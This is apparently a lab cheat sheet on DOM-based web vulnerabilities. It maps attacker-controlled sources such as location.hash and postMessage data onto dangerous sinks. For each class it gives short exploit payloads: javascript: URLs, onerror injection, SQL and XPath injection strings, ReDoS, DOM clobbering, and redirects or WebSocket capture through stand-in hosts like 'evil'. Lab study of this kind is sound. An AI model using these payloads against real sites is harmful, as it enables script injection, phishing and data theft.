# DOM-based

Taint flow: find an attacker-controlled **source**, trace it through the JS to a dangerous
**sink**, then exploit per that sink's row. (DOM-based XSS is in `xss.md`.)

## 1. Recon

```
python -m lib.dom.scan <lab-url>
```

Fetches the page + its external `.js` and lists every source/sink hit with `file:line`.
Read the code around a sink hit to confirm the source actually reaches it, then jump to §3.

## 2. Sources

| Source | Control it by |
|---|---|
| `location` / `document.URL` / `documentURI` / `URLUnencoded` / `baseURI` | the URL you load: fragment `#…`, query `?…`, path |
| `document.referrer` | host a page that links to the lab; its URL becomes the referrer |
| `window.name` | set `window.name` on your page, then navigate/open the lab in it |
| `document.cookie` | a cookie-manipulation sink, or a cookie set on the same site |
| `localStorage` / `sessionStorage` / `indexedDB` / `Database` | poison the store via another sink / an earlier page load |
| `history.state` | `history.pushState`/`replaceState` data read back as a source |
| web message (`e.data`) | exploit-server `<iframe>` + `postMessage` |

## 3. Sink → exploit

`src` = the attacker source (e.g. `location.hash`). Each cell reads **`payload → result`**:
put `payload` into `src`.

| # | Class | Sinks (grep for) | Exploit (`payload → result`) |
|---|---|---|---|
| 1 | Open redirection | `location.*`, `open()`, `element.srcdoc`, `XMLHttpRequest.{open,send}()`, `jQuery.ajax()`, `$.ajax()` | `src=javascript:alert()` → arbitrary JS exec; `src=https://evil/` → off-site redirect (phishing) |
| 2 | Cookie manipulation | `document.cookie =` | `src=#name=value` → writes a cookie → read back into a sink → arbitrary JS exec |
| 3 | JavaScript injection | `eval()`, `Function()`, `setTimeout()`, `setInterval()`, `setImmediate()`, `execCommand()`, `execScript()`, `msSetImmediate()`, `range.createContextualFragment()`, `crypto.generateCRMFRequest()` | `src=alert()` → arbitrary JS exec |
| 4 | Document-domain manipulation | `document.domain =` | `src=parent-domain` → SOP relaxed → script the cross-frame page |
| 5 | WebSocket-URL poisoning | `new WebSocket()` | `src=wss://evil/` → capture sent data / inject server data into the read sink |
| 6 | Link manipulation | `element.href/.src/.action =` | `src=javascript:alert()` → arbitrary JS exec; `src=https://evil/` → off-site redirect (phishing) |
| 7 | Web message manipulation | `innerHTML`/`eval`/`location` (fed by a `message` listener's `e.data`) | `src=<img src=1 onerror=alert()>` / JS expr / `javascript:` URL → arbitrary JS exec; weak `e.origin` check (`indexOf`/`endsWith`) → send from `evil.com.normal.com` |
| 8 | Ajax request-header manipulation | `XMLHttpRequest.setRequestHeader()`, `.open()`, `.send()`, `jQuery.globalEval()`, `$.globalEval()` | `src=<header value>` → server reflects/acts on the header; `src=alert()` into `globalEval` → arbitrary JS exec |
| 9 | Local file-path manipulation | `FileReader.readAs{ArrayBuffer,BinaryString,DataURL,Text,File}()`, `root.getFile()` | `src=<file/path>` → read attacker-chosen data (or write a sensitive path) |
| 10 | Client-side SQL injection | `executeSql()` | `src=' OR 1=1--` → read/alter local DB rows |
| 11 | HTML5-storage manipulation | `sessionStorage.setItem()`, `localStorage.setItem()` | `src=<payload>` → writes a store key → read back into a sink → arbitrary JS exec |
| 12 | Client-side XPath injection | `document.evaluate()`, `element.evaluate()` | `src=' or '1'='1` → subvert the query / dump nodes |
| 13 | Client-side JSON injection | `JSON.parse()`, `jQuery.parseJSON()`, `$.parseJSON()` | `src=<injected JSON>` → alter the parsed structure → subvert logic |
| 14 | DOM-data manipulation | `script.*`, `element.*`, `document.*`, `history.{pushState,replaceState}()` | `src=<attr value>` → attribute injection (`href`/`src`) / defacement |
| 15 | Denial of service | `requestFileSystem()`, `RegExp()` | `src=<evil regex>` → ReDoS; quota fill → hang the tab |
| 16 | DOM clobbering | (no JS sink) `var x = window.x \|\| {}` then `x.prop` used by a sink | `<a id=x name=prop href=…>` → clobbers `window.x` → feeds the sink |
